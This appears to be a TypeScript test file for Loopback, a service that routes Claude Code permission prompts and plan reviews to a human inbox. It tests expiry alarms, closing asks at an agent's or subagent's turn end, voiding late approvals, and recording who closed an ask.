	it("sets the store's alarm for an hour after its call last waited on it, one more job of the alarm's", async () => {
		const caller = callerIn(crypto.randomUUID());
		await askPermission(caller, bash("pnpm lint"), waiting(300));

		const waited = await runInDurableObject(stubOf(caller), (_, state) => ({
			alarm: state.storage.getAlarm(),
			last: state.storage.sql
				.exec<{ last: string }>("SELECT last_waited_at AS last FROM asks WHERE hook IS NOT NULL")
				.one().last,
		}));

		expect(await waited.alarm).toBe(Date.parse(waited.last) + 60 * 60_000);
	});

	it("notes a call's waiting on it every minute, not every ten, as it closes an hour after the last", async () => {
		const caller = callerIn(crypto.randomUUID());
		await askPermission(caller, bash("pnpm lint"), waiting(300));
		const askId = await openedIn(caller);
		await waitedLast(caller, askId, 2);
		// The same call again rejoins the ask, and waits on it.
		await askPermission(caller, bash("pnpm lint"), waiting(300));

		const last = await runInDurableObject(stubOf(caller), (_, state) =>
			Date.parse(
				state.storage.sql
					.exec<{ last: string }>("SELECT last_waited_at AS last FROM asks WHERE id = ?", askId)
					.one().last,
			),
		);

		expect(Date.now() - last).toBeLessThan(60_000);
	});

	it("keeps the store's alarm set while an agent waits on it, and puts it off when it comes due with one waiting", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = askPermission(caller, bash("pnpm lint"), waiting(20_000));
		const askId = await openedIn(caller);

		const stateOf = () =>
			runInDurableObject(stubOf(caller), async (_, state) => ({
				alarm: await state.storage.getAlarm(),
				last: state.storage.sql
					.exec<{ last: string }>("SELECT last_waited_at AS last FROM asks WHERE id = ?", askId)
					.one().last,
				waiters: state.getWebSockets().length,
			}));

		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		for (let tries = 0; tries < 50 && (await stateOf()).waiters === 0; tries++) {
			// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
			await pause(100);
		}

		const waited = await stateOf();
		expect(waited.waiters).toBeGreaterThan(0);
		expect(waited.alarm).toBe(Date.parse(waited.last) + 60 * 60_000);

		// An hour on from when it was last noted, with the agent still waiting: the store restarts,
		// as a deploy restarts it, and its alarm runs.
		await waitedLast(caller, askId, 61);
		await evictDurableObject(stubOf(caller));
		expect(await runDurableObjectAlarm(stubOf(caller))).toBe(true);
		expect((await read(caller, askId)).status).toBe("awaiting_human");
		const put = await stateOf();
		expect(Date.now() - Date.parse(put.last)).toBeLessThan(60_000);
		expect(put.alarm).toBe(Date.parse(put.last) + 60 * 60_000);

		await reply(caller, askId, { outcome: "dismissed" });
		await call;
	});

	it("closes as expired after an hour with no one waiting, and is never an allow", async () => {
		const caller = callerIn(crypto.randomUUID());
		await askPermission(caller, bash("pnpm test"), waiting(300));
		await askPermission(caller, bash("pnpm build"), waiting(300));
		await reviewPlan(caller, planned(PLAN), waiting(300));

		const plain = await core().askQuestion(
			caller,
			{ questions: [{ question: "Not a hook's?" }], project: "loopback" },
			undefined,
			undefined,
			undefined,
		);

		if (plain.outcome !== "started") {
			throw new Error(plain.outcome);
		}

		const { body } = ok(await core().Snapshots_read(caller, {}));

		const idOf = (title: string) =>
			body.open.find((ask) =>
				ask.kind === "question"
					? ask.prompt.questions[0]?.question === title
					: ask.prompt.title === title,
			)?.id ?? "";

		const expired = idOf('Run "pnpm test"?');
		const recent = idOf('Run "pnpm build"?');
		const planId = idOf("Plan: add farewell");
		await waitedLast(caller, expired, 61);
		await waitedLast(caller, planId, 61);
		await waitedLast(caller, recent, 59);
		await waitedLast(caller, plain.askId, 61);

		// The alarm the store set for an hour on, run now by the store as it restarts, which runs
		// every job: one that knows when its jobs are due runs each only once it is.
		await evictDurableObject(stubOf(caller));
		expect(await runDurableObjectAlarm(stubOf(caller))).toBe(true);

		for (const askId of [expired, planId]) {
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			const ask = await read(caller, askId);
			expect(ask.status, askId).toBe("closed");
			expect(ask.thread.at(-1)).toEqual({
				author: "agent",
				closed: "Expired: nothing waited on it for an hour.",
				origin: "expiry",
				at: expect.any(String),
			});
		}

		expect((await read(caller, recent)).status).toBe("awaiting_human");
		expect((await read(caller, plain.askId)).status).toBe("awaiting_human");

		// The same call again is a new ask for the person: the expired one can't be answered.
		const again = askPermission(caller, bash("pnpm test"), waiting(300));
		expect(answerOf(await again)).toBe(
			decided({
				behavior: "deny",
				message: "Waiting for permission in Loopback. Make the same call again to keep waiting.",
			}),
		);
		expect((await asksIn(caller)).length).toBe(5);
	});

	it("voids, as it expires, a reply on it no call has taken, as a question asked back", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await askPermission(caller, bash("rm -rf build"), waiting(300));

		if (first.outcome !== "waiting") {
			throw new Error(first.outcome);
		}

		await reply(caller, first.askId, { outcome: "follow_up", question: "Which build?" });
		await waitedLast(caller, first.askId, 61);
		await evictDurableObject(stubOf(caller));
		expect(await runDurableObjectAlarm(stubOf(caller))).toBe(true);
		expect((await read(caller, first.askId)).thread.at(-1)).toMatchObject({
			author: "agent",
			origin: "expiry",
		});
		// Nothing delivered it: it is voided with the close, not marked delivered.
		expect(await repliesOn(caller, first.askId)).toEqual([{ delivered: 0, voided: 1 }]);
	});
});

/**
 * A hook's input as Claude Code fills it from its event's payload: each `${path}` from the
 * payload, and one the payload lacks as "", as `${agent_id}` fills in the main agent.
 */
const filled = (
	template: Readonly<Record<string, string>>,
	payload: JsonObject,
): TerminalAnsweredInput => {
	const input: Partial<TerminalAnsweredInput> = Object.fromEntries(
		Object.entries(template).map(([field, value]) => [
			field,
			value.replaceAll(/\$\{([^}]+)\}/g, (_, path: string) => {
				const found = path
					.split(".")
					.reduce<unknown>(
						(at, part) =>
							Predicate.isObjectOrArray(at) && Predicate.hasProperty(at, part)
								? at[part]
								: undefined,
						payload,
					);

				return Predicate.isString(found) ? found : "";
			}),
		]),
	);

	// SAFETY: the templates fill in every field of a terminal answer, each a string.
	// oxlint-disable-next-line typescript/no-unsafe-type-assertion -- the filled template is read as this shape: checking it would add a refusal the test doesn't make today
	return input as TerminalAnsweredInput;
};

/** A Bash call's permission prompt as the plugin sends it: the main agent's agent is "". */
const prompted = (command: string, agent = "", session = "session-1"): PermissionInput => ({
	...bash(command, session),
	agent,
});

/** A plan's review as the plugin sends it. */
const plannedBy = (planText: string, agent = "", session = "session-1"): PlanReviewInput => ({
	...planned(planText, session),
	agent,
});

const answered = (caller: Caller, input: TerminalAnsweredInput) =>
	core().terminalAnswered(caller, input);

const closed = (count: number) => ({ outcome: "closed", closed: count });

/** How an ask stands: its status and the last turn of its thread, its time left out. */
const standing = async (caller: Caller, askId: string) => {
	const ask = await read(caller, askId);
	const { at: _at, ...last } = ask.thread.at(-1) ?? { at: "" };

	return { status: ask.status, last };
};

/** The terminal's close, with the reason the person sees. */
const closedAs = (reason: string) => ({
	status: "closed",
	last: { author: "agent", closed: reason, origin: "terminal" },
});

/** The ask `call` opens in the caller's store. */
// oxlint-disable-next-line typescript/no-unnecessary-type-parameters -- conflict: no-unknown-parameters refuses unknown in the type of a call whose answer is only awaited, and no declared type takes what every caller's call answers
const opens = async <A>(caller: Caller, call: () => A) => {
	const before = await asksIn(caller);
	await call();
	const made = (await asksIn(caller)).filter((id) => !before.includes(id));
	expect(made).toHaveLength(1);

	return made[0] ?? "";
};

/** The ids of the caller's open asks, sorted. */
const openIn = async (caller: Caller) =>
	ok(await core().Snapshots_read(caller, {}))
		.body.open.map((ask) => ask.id)
		.toSorted();

/**
 * What a wait opened on the ask's opening turn hears first, as a call's wait reconnecting on it is
 * told: "reply" when the store found a reply there for it to take, which it sends as it accepts the
 * wait, or else "pong", the answer to the wait's own ping.
 */
const firstFrame = async (caller: Caller, askId: string) => {
	const response = await personStub(caller.space, caller.actor.id).fetch(
		`http://space/wait/${askId}/0`,
		{ headers: { Upgrade: "websocket" } },
	);

	const socket = response.webSocket;

	if (response.status !== 101 || socket === null) {
		throw new Error(`HTTP ${response.status}`);
	}

	const heard = new Promise<string>((resolve) => {
		socket.addEventListener("message", (event) => resolve(String(event.data)), { once: true });
	});

	socket.accept();
	socket.send("ping");
	const frame = await heard;
	socket.close(1000, "Done.");

	return frame;
};

/** The same call again, answered at once from a reply it rejoins, or else waiting on a new ask. */
const callAgain = async (caller: Caller, input: PermissionInput) => {
	const again = await askPermission(caller, input, waiting(300));

	if (again.outcome !== "replied" && again.outcome !== "waiting") {
		throw new Error(again.outcome);
	}

	return { askId: again.askId, answer: answerOf(again) };
};

const stores = async () => (await listDurableObjectIds(personStores())).length;

describe("terminal_answered", () => {
	const ALLOW: Reply = {
		outcome: "answered",
		version: 1,
		answers: [{ question: "1", selected: ["Allow"] }],
	};

	const WAITING_DENY = decided({
		behavior: "deny",
		message: "Waiting for permission in Loopback. Make the same call again to keep waiting.",
	});

	/**
	 * What the Loopback plugin's hooks send terminal_answered, word for word as its hooks.json has
	 * them, which the plugin's own test holds exactly: ExitPlanMode's PostToolUse, Stop, and
	 * SubagentStop, StopFailure and TeammateIdle alike.
	 */
	const SENDS = {
		plan: {
			event: "plan",
			session: "${session_id}",
			agent: "${agent_id}",
			plan: "${tool_response.plan}",
		},
		turn: { event: "turn", session: "${session_id}" },
		subagentTurn: { event: "subagent_turn", session: "${session_id}", agent: "${agent_id}" },
	} as const;

	/** PostToolUse on ExitPlanMode, in the main agent, or in the subagent `agent` names. */
	const exitPlanMode = (planText: string, session = "session-1", agent?: string) =>
		filled(
			SENDS.plan,
			agent === undefined
				? { session_id: session, tool_response: { plan: planText, filePath: PLAN_FILE } }
				: {
						session_id: session,
						agent_id: agent,
						tool_response: { plan: planText, filePath: PLAN_FILE },
					},
		);

	/** Stop: the main agent's turn ended. */
	const stop = (session = "session-1") => filled(SENDS.turn, { session_id: session });

	/** SubagentStop (or TeammateIdle) for `agent`, or for an internal agent that carries no id. */
	const subagentStop = (agent?: string, session = "session-1") =>
		filled(
			SENDS.subagentTurn,
			agent === undefined ? { session_id: session } : { session_id: session, agent_id: agent },
		);

	const OPEN = { status: "awaiting_human", last: {} };

	/**
	 * A permission prompt Claude Code's own prompt answered first, so its hook's call stopped waiting
	 * with no decision, which the person then allows in the inbox, late: it closes, holding an Allow
	 * no call has taken.
	 */
	const allowedLate = async (caller: Caller, input: PermissionInput) => {
		const first = await askPermission(caller, input, waiting(300));

		if (first.outcome !== "waiting") {
			throw new Error(first.outcome);
		}

		expect(await replyFared(caller, first.askId, ALLOW)).toBe("taken");
		expect((await read(caller, first.askId)).status).toBe("closed");

		return first.askId;
	};

	it("closes the plan review showing the plan ExitPlanMode went ahead with, at once, as approved in the terminal, and answers the call waiting on it with no decision", async () => {
		const caller = callerIn(crypto.randomUUID());
		const waited = reviewPlan(caller, plannedBy(PLAN));
		const askId = await openedIn(caller);

		// Another plan is a round the terminal never saw; another session's or a subagent's is theirs.
		for (const input of [
			exitPlanMode(REVISED),
			exitPlanMode(PLAN, "session-2"),
			exitPlanMode(PLAN, "session-1", "a1"),
		]) {
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			expect(await answered(caller, input), JSON.stringify(input)).toEqual(closed(0));
		}

		expect(await standing(caller, askId)).toEqual(OPEN);
		expect(await answered(caller, exitPlanMode(PLAN))).toEqual(closed(1));
		expect(await standing(caller, askId)).toEqual(closedAs("Approved in the terminal."));
		// Not the deny an agent's close or an expiry gives a plan: the harness decided already.
		expect(answerOf(await waited)).toBe("{}");
	});

	it("closes a subagent's plan review by its own plan, leaving the main agent's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const short = waiting(300);
		const main = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), short));
		const sub = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN, "a1"), short));
		expect(await answered(caller, exitPlanMode(PLAN, "session-1", "a1"))).toEqual(closed(1));
		expect(await standing(caller, sub)).toEqual(closedAs("Approved in the terminal."));
		expect(await standing(caller, main)).toEqual(OPEN);
	});

	it("leaves an ask the person already decided in the inbox as they decided it", async () => {
		const caller = callerIn(crypto.randomUUID());
		const denied = askPermission(caller, prompted("pnpm test"));
		const askId = await openedIn(caller);
		await reply(caller, askId, {
			outcome: "answered",
			version: 1,
			answers: [{ question: "1", selected: ["Deny"] }],
		});
		await denied;
		const before = await read(caller, askId);
		expect(await answered(caller, stop())).toEqual(closed(0));
		expect(await read(caller, askId)).toEqual(before);

		const planCaller = callerIn(crypto.randomUUID());
		const planning = reviewPlan(planCaller, plannedBy(PLAN));
		const reviewId = await openedIn(planCaller);
		await reply(planCaller, reviewId, { outcome: "approved", version: 1 });
		await planning;
		const planDecided = await read(planCaller, reviewId);
		expect(await answered(planCaller, exitPlanMode(PLAN))).toEqual(closed(0));
		expect(await answered(planCaller, stop())).toEqual(closed(0));
		expect(await read(planCaller, reviewId)).toEqual(planDecided);
	});

	it("closes at the main agent's turn end, as Stop sends it, that agent's open hook asks alone", async () => {
		const caller = callerIn(crypto.randomUUID());
		const short = waiting(300);
		const main = await opens(caller, () => askPermission(caller, prompted("main"), short));
		const planAsk = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), short));
		// The same input from two subagents, and from the main agent of another session.
		const a1 = await opens(caller, () => askPermission(caller, prompted("main", "a1"), short));
		const a2 = await opens(caller, () => askPermission(caller, prompted("main", "a2"), short));

		const other = await opens(caller, () =>
			askPermission(caller, prompted("main", "", "session-2"), short),
		);

		const plain = await core().askQuestion(
			caller,
			{ questions: [{ question: "Not a hook's?" }], project: "loopback" },
			undefined,
			undefined,
			undefined,
		);

		if (plain.outcome !== "started") {
			throw new Error(plain.outcome);
		}

		expect(stop()).toEqual({ event: "turn", session: "session-1" });
		expect(await answered(caller, stop())).toEqual(closed(2));
		expect(await openIn(caller)).toEqual([a1, a2, other, plain.askId].toSorted());
		expect(await standing(caller, main)).toEqual(closedAs("Closed when the agent's turn ended."));
		expect(await standing(caller, planAsk)).toEqual(
			closedAs("Closed when the agent's turn ended."),
		);
		expect(await answered(caller, stop())).toEqual(closed(0));
	});

	it("closes at a subagent's turn end, as SubagentStop sends it, that agent's open hook asks alone", async () => {
		const caller = callerIn(crypto.randomUUID());
		const short = waiting(300);
		const main = await opens(caller, () => askPermission(caller, prompted("pnpm test"), short));
		const a1 = await opens(caller, () => askPermission(caller, prompted("pnpm test", "a1"), short));
		const a2 = await opens(caller, () => askPermission(caller, prompted("pnpm test", "a2"), short));
		expect(await answered(caller, subagentStop("a1"))).toEqual(closed(1));
		expect(await standing(caller, a1)).toEqual(closedAs("Closed when the agent's turn ended."));
		expect(await openIn(caller)).toEqual([main, a2].toSorted());
	});

	it("closes nothing at a subagent's turn end that names no agent, as an internal agent's might", async () => {
		const caller = callerIn(crypto.randomUUID());
		const short = waiting(300);
		const main = await opens(caller, () => askPermission(caller, prompted("pnpm test"), short));
		const planAsk = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), short));
		const a1 = await opens(caller, () => askPermission(caller, prompted("pnpm test", "a1"), short));
		expect(subagentStop()).toEqual({ event: "subagent_turn", session: "session-1", agent: "" });

		for (const input of [
			subagentStop(),
			{ event: "subagent_turn", session: "session-1" } as const,
		]) {
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			expect(await answered(caller, input), JSON.stringify(input)).toEqual(closed(0));
		}

		expect(await openIn(caller)).toEqual([main, planAsk, a1].toSorted());
	});

	it("leaves at a turn's end, for the agent's next call, a plan's review that owes it a reply no call has taken, and closes a prompt that owes one", async () => {
		const caller = callerIn(crypto.randomUUID());
		const short = waiting(300);
		const review = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), short));
		const asked = await opens(caller, () => askPermission(caller, prompted("rm -rf build"), short));
		const plain = await opens(caller, () => askPermission(caller, prompted("pnpm test"), short));
		// With no call waiting, so no call takes them: changes asked on the plan, a question asked back.
		await reply(caller, review, {
			outcome: "changes_requested",
			version: 1,
			comment: "Two steps.",
		});
		await reply(caller, asked, { outcome: "follow_up", question: "Which build?" });
		expect(await answered(caller, stop())).toEqual(closed(2));
		expect(await standing(caller, plain)).toEqual(closedAs("Closed when the agent's turn ended."));
		// A review is a conversation that can span turns; a prompt is about a call the turn ended.
		expect((await read(caller, review)).status).toBe("awaiting_agent");
		expect(await standing(caller, asked)).toEqual(closedAs("Closed when the agent's turn ended."));
		// Its question back was never delivered: the close voids it, and records no delivery.
		expect(await repliesOn(caller, asked)).toEqual([{ delivered: 0, voided: 1 }]);
		expect(await repliesOn(caller, review)).toEqual([{ delivered: 0, voided: 0 }]);
		// The agent's next ExitPlanMode is handed the request, not a fresh review.
		const next = await reviewPlan(caller, plannedBy(REVISED), short);
		expect(next.outcome === "replied" && next.askId).toBe(review);
		expect(answerOf(next)).toContain("Two steps.");
		// The same call again asks afresh, its question back behind it.
		const again = await callAgain(caller, prompted("rm -rf build"));
		expect(again.askId).not.toBe(asked);
		expect(again.answer).toBe(WAITING_DENY);
	});

	it("closes a prompt for good at its turn's end: a late Allow is refused, and the same call again opens a new ask", async () => {
		const caller = callerIn(crypto.randomUUID());
		const waited = askPermission(caller, prompted("rm -rf build"));
		const askId = await openedIn(caller);
		expect(await answered(caller, stop())).toEqual(closed(1));
		expect(answerOf(await waited)).toBe("{}");
		// The person, still looking at it in the inbox, allows it: too late to reach anything.
		expect(await replyFared(caller, askId, ALLOW)).toBe("409 ask.closed");
		const again = await askPermission(caller, prompted("rm -rf build"), waiting(300));
		expect(answerOf(again)).toBe(WAITING_DENY);
		expect(again.outcome === "waiting" && again.askId).not.toBe(askId);
		expect(await asksIn(caller)).toHaveLength(2);
	});

	it("ends a prompt for good at its turn's end though a late Allow closed it first: the same call after asks afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await allowedLate(caller, prompted("rm -rf build"));
		// Stop finds nothing open to close, and voids the Allow no call took.
		expect(await answered(caller, stop())).toEqual(closed(0));
		const again = await callAgain(caller, prompted("rm -rf build"));
		expect(again.answer).toBe(WAITING_DENY);
		expect(again.askId).not.toBe(askId);
		// Recorded as voided, never as delivered, which it never was.
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 1 }]);
	});

	it("hands a reply its turn's end voided to nothing, not even a wait reconnecting on its prompt", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await allowedLate(caller, prompted("rm -rf build"));
		// Before the turn ends, a wait on the prompt is handed the late Allow.
		expect(await firstFrame(caller, askId)).toBe("reply");
		expect(await inSpace(caller, takeReply(askId, 0))).toMatchObject({ askId, seq: 1 });
		expect(await answered(caller, stop())).toEqual(closed(0));
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 1 }]);
		// After, the same wait is handed nothing.
		expect(await firstFrame(caller, askId)).toBe("pong");
		expect(await inSpace(caller, takeReply(askId, 0))).toBeNull();
	});

	it("ends a prompt for good at its turn's end though its abandoned call took the late Allow: that call's cancel after hands it to no later call", async () => {
		const caller = callerIn(crypto.randomUUID());

		// The hook's call Claude Code left waiting once its own prompt answered, under its name.
		const abandoned = askPermission(caller, prompted("rm -rf build"), {
			...waiting(10_000),
			call: "call-1",
		});

		const askId = await openedIn(caller);
		// The person allows it in the inbox, late: the waiting call takes the Allow.
		await reply(caller, askId, ALLOW);
		expect(answerOf(await abandoned)).toBe(decided({ behavior: "allow" }));
		expect(await answered(caller, stop())).toEqual(closed(0));
		// The call's cancel lands within the take-back window of its taking the Allow.
		await core().cancelCall(caller, "call-1");
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 1, voided: 1 }]);
		const again = await callAgain(caller, prompted("rm -rf build"));
		expect(again.answer).toBe(WAITING_DENY);
		expect(again.askId).not.toBe(askId);
	});

	/**
	 * A permission call whose turn ends in its check, before it hands the person's Allow over, that its
	 * caller is still there (`replyTo`): its laps never come round within its budget, so its only call
	 * of `progress` after the first is that check. Answers the prompt, the call's outcome, and what the
	 * turn's end answered.
	 */
	const endedInHandOver = async (caller: Caller, input: PermissionInput) => {
		let ended: Promise<unknown> | undefined;

		const handingOver = askPermission(caller, input, {
			budgetMs: 10_000,
			keepAliveMs: 60_000,
			progress: async (lap) => {
				if (lap >= 1 && ended === undefined) {
					ended = answered(caller, stop());
					await ended;
				}
			},
		});

		const askId = await openedIn(caller);
		await reply(caller, askId, ALLOW);
		const outcome = await handingOver;

		return { askId, outcome, ended: await ended };
	};

	it("hands a call that names no prompt no Allow its turn's end voided while the call was handing it over, and the same call after asks afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const { askId, outcome, ended } = await endedInHandOver(caller, prompted("rm -rf build"));
		expect(ended, "the turn ended in the hand-over").toEqual(closed(0));
		expect(answerOf(outcome)).not.toBe(decided({ behavior: "allow" }));
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 1 }]);
		const again = await callAgain(caller, prompted("rm -rf build"));
		expect(again.answer).toBe(WAITING_DENY);
		expect(again.askId).not.toBe(askId);
	});

	it("hands a prompt's call no Allow its turn's end voided while the call was handing it over, and its try after is over", async () => {
		const caller = callerIn(crypto.randomUUID());
		const input = { ...prompted("rm -rf build"), promptId: crypto.randomUUID() };
		const { askId, outcome, ended } = await endedInHandOver(caller, input);
		expect(ended, "the turn ended in the hand-over").toEqual(closed(0));
		expect(answerOf(outcome)).not.toBe(decided({ behavior: "allow" }));
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 1 }]);
		expect(await askPermission(caller, input, waiting(300))).toEqual({ outcome: "not_opened" });
		expect(await asksIn(caller)).toEqual([askId]);
	});

	it("runs no settings hook's call on an Allow its prompt took, when a turn's end comes while the call hands it over", async () => {
		const caller = callerIn(crypto.randomUUID());
		const prompt = { ...prompted("rm -rf build"), promptId: crypto.randomUUID() };
		const promptCall = askPermission(caller, prompt);
		const askId = await openedIn(caller);
		const { promise: joined, resolve: join } = Promise.withResolvers<void>();
		let ended: Promise<unknown> | undefined;

		// The settings hook's call joins the prompt's ask (`findPrompted`). Its laps never come round
		// within its budget, so its second call of `progress` is the check before it hands the Allow
		// over: there it waits for the prompt's call to be handed the Allow, and the turn ends.
		const hookCall = askPermission(caller, prompted("rm -rf build"), {
			budgetMs: 10_000,
			keepAliveMs: 60_000,
			progress: async (lap) => {
				if (lap === 0) {
					join();
				} else if (ended === undefined) {
					await promptCall;
					ended = answered(caller, stop());
					await ended;
				}
			},
		});

		await joined;
		await reply(caller, askId, ALLOW);
		expect(answerOf(await promptCall)).toBe(decided({ behavior: "allow" }));
		const hooked = await hookCall;
		expect(await ended, "the turn ended in the hand-over").toEqual(closed(0));
		expect(answerOf(hooked)).not.toBe(decided({ behavior: "allow" }));
	});

	it("ends a subagent's prompts for good at its turn's end, as SubagentStop sends it, and no other agent's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const a1 = await allowedLate(caller, prompted("rm -rf build", "a1"));
		const main = await allowedLate(caller, prompted("rm -rf build"));
		const a2 = await allowedLate(caller, prompted("rm -rf build", "a2"));
		const other = await allowedLate(caller, prompted("rm -rf build", "a1", "session-2"));
		expect(await answered(caller, subagentStop("a1"))).toEqual(closed(0));
		const again = await callAgain(caller, prompted("rm -rf build", "a1"));
		expect(again.answer).toBe(WAITING_DENY);
		expect(again.askId).not.toBe(a1);

		// The main agent, the other subagent and the same subagent of another session are still in
		// their turns: each identical call is handed the person's Allow.
		for (const [input, askId] of [
			[prompted("rm -rf build"), main],
			[prompted("rm -rf build", "a2"), a2],
			[prompted("rm -rf build", "a1", "session-2"), other],
		] as const) {
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			expect(await callAgain(caller, input), JSON.stringify(input)).toEqual({
				askId,
				answer: decided({ behavior: "allow" }),
			});
		}
	});

	it("hands a late Allow to the next identical call while its turn goes on", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await allowedLate(caller, prompted("rm -rf build"));
		expect(await callAgain(caller, prompted("rm -rf build"))).toEqual({
			askId,
			answer: decided({ behavior: "allow" }),
		});
	});

	it("leaves a plan's review approved late in the inbox to the next call with that plan, past its turn's end", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await reviewPlan(caller, plannedBy(PLAN), waiting(300));

		if (first.outcome !== "waiting") {
			throw new Error(first.outcome);
		}

		await reply(caller, first.askId, { outcome: "approved", version: 1 });
		expect((await read(caller, first.askId)).status).toBe("closed");
		expect(await answered(caller, stop())).toEqual(closed(0));
		const next = await reviewPlan(caller, plannedBy(PLAN), waiting(300));
		expect(next.outcome === "replied" && next.askId).toBe(first.askId);
		expect(decisionOf(answerOf(next))).toMatchObject({ behavior: "allow" });
		expect(await repliesOn(caller, first.askId)).toEqual([{ delivered: 1, voided: 0 }]);
	});

	it("leaves a plan's review open at its turn's end when a request for changes lands after the turn's end found it open, before it closes", async () => {
		const caller = callerIn(crypto.randomUUID());
		const review = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), waiting(300)));
		const changes: Reply = { outcome: "changes_requested", version: 1, comment: "Two steps." };

		// The turn's end finds the review open, owing nothing; the request lands before it would close.
		const closedThen = await inSpace(
			caller,
			terminal({ input: stop(), actor: caller.actor }),
			replyingFirst(review, changes, caller.actor),
		);

		expect(closedThen).toBe(0);
		expect((await read(caller, review)).status).toBe("awaiting_agent");
		// Never marked delivered by a close: the agent's next ExitPlanMode is handed it.
		expect(await deliveries(caller, review)).toEqual([{ seq: 1, deliveredAt: null }]);
		const next = await reviewPlan(caller, plannedBy(REVISED), waiting(300));
		expect(next.outcome === "replied" && next.askId).toBe(review);
		expect(answerOf(next)).toContain("Two steps.");
	});

	it("closes a review unless it owes its agent a reply no call has taken, deciding inside the close (closeUnlessOwed)", async () => {
		const caller = callerIn(crypto.randomUUID());
		const owing = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), waiting(300)));
		await reply(caller, owing, { outcome: "changes_requested", version: 1, comment: "Two steps." });

		const owingNothing = await opens(caller, () =>
			reviewPlan(caller, plannedBy(PLAN, "a1"), waiting(300)),
		);

		expect(await inSpace(caller, closeUnlessOwed(owing, TURN_ENDED, "terminal"))).toBeUndefined();
		expect((await read(caller, owing)).status).toBe("awaiting_agent");
		expect(await deliveries(caller, owing)).toEqual([{ seq: 1, deliveredAt: null }]);
		expect(
			await inSpace(caller, closeUnlessOwed(owingNothing, TURN_ENDED, "terminal")),
		).toMatchObject({ id: owingNothing, status: "closed" });
		expect(await standing(caller, owingNothing)).toEqual(closedAs(TURN_ENDED));
	});

	it("closes a plan the terminal approved for good, even with a request for changes no call took", async () => {
		const caller = callerIn(crypto.randomUUID());
		const review = await opens(caller, () => reviewPlan(caller, plannedBy(PLAN), waiting(300)));
		await reply(caller, review, {
			outcome: "changes_requested",
			version: 1,
			comment: "Two steps.",
		});
		// The terminal went ahead with the plan the review shows: the request is behind it.
		expect(await answered(caller, exitPlanMode(PLAN))).toEqual(closed(1));
		expect(await standing(caller, review)).toEqual(closedAs("Approved in the terminal."));
		// Nothing delivered the request: it is voided with the close, not marked delivered.
		expect(await repliesOn(caller, review)).toEqual([{ delivered: 0, voided: 1 }]);
		// So the same plan again is a new review, and no call is handed the stale request.
		const again = await reviewPlan(caller, plannedBy(PLAN), waiting(300));
		expect(again.outcome === "waiting" && again.askId).not.toBe(review);
		expect(answerOf(again)).not.toContain("Two steps.");
	});

	it("opens a new review for the same plan after the terminal approved it", async () => {
		const caller = callerIn(crypto.randomUUID());
		await reviewPlan(caller, plannedBy(PLAN), waiting(300));
		const reviewId = await openedIn(caller);
		expect(await answered(caller, exitPlanMode(PLAN))).toEqual(closed(1));
		const again = await reviewPlan(caller, plannedBy(PLAN), waiting(300));
		expect(again.outcome === "waiting" && again.askId).not.toBe(reviewId);
		expect(await asksIn(caller)).toHaveLength(2);
	});

	it("answers a plan's call waiting at its turn's end with no decision", async () => {
		const caller = callerIn(crypto.randomUUID());
		const waited = reviewPlan(caller, plannedBy(PLAN));
		await openedIn(caller);
		expect(await answered(caller, stop())).toEqual(closed(1));
		expect(answerOf(await waited)).toBe("{}");
	});

	it("records who closed an ask, so an agent's close worded as the terminal's stays the agent's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const waited = reviewPlan(caller, plannedBy(PLAN));
		const askId = await openedIn(caller);
		await core().closeAsk(caller, { askId, reason: "Approved in the terminal." });
		expect(await standing(caller, askId)).toEqual({
			status: "closed",
			last: { author: "agent", closed: "Approved in the terminal.", origin: "agent" },
		});
		// An agent's close of a plan is the deny it always was, not the terminal's no decision.
		expect(answerOf(await waited)).toBe(
			decided({ behavior: "deny", message: "The plan review was closed in Loopback." }),
		);
		const told = await core().readAsk(caller, { askId });
		expect(told.outcome === "read" && told.message).toContain(
			"You closed it: Approved in the terminal.",
		);

		const other = callerIn(crypto.randomUUID());
		await reviewPlan(other, plannedBy(PLAN), waiting(300));
		const theirs = await openedIn(other);
		await answered(other, exitPlanMode(PLAN));
		const toldTheirs = await core().readAsk(other, { askId: theirs });
		expect(toldTheirs.outcome === "read" && toldTheirs.message).toContain(
			"Approved in the terminal.",
		);
		expect(toldTheirs.outcome === "read" && toldTheirs.message).not.toContain("You closed it");
	});

	it("closes nothing for a plan larger than any review can show, and reaches no store", async () => {
		const before = await stores();
		const huge = "#".repeat(MAX_ASK_BYTES + 1);
		expect(await answered(callerIn(crypto.randomUUID()), exitPlanMode(huge))).toEqual(closed(0));
		expect(await stores()).toBe(before);
		// One that fits reaches its caller's store, though it closes nothing either.
		expect(await answered(callerIn(crypto.randomUUID()), exitPlanMode(PLAN))).toEqual(closed(0));
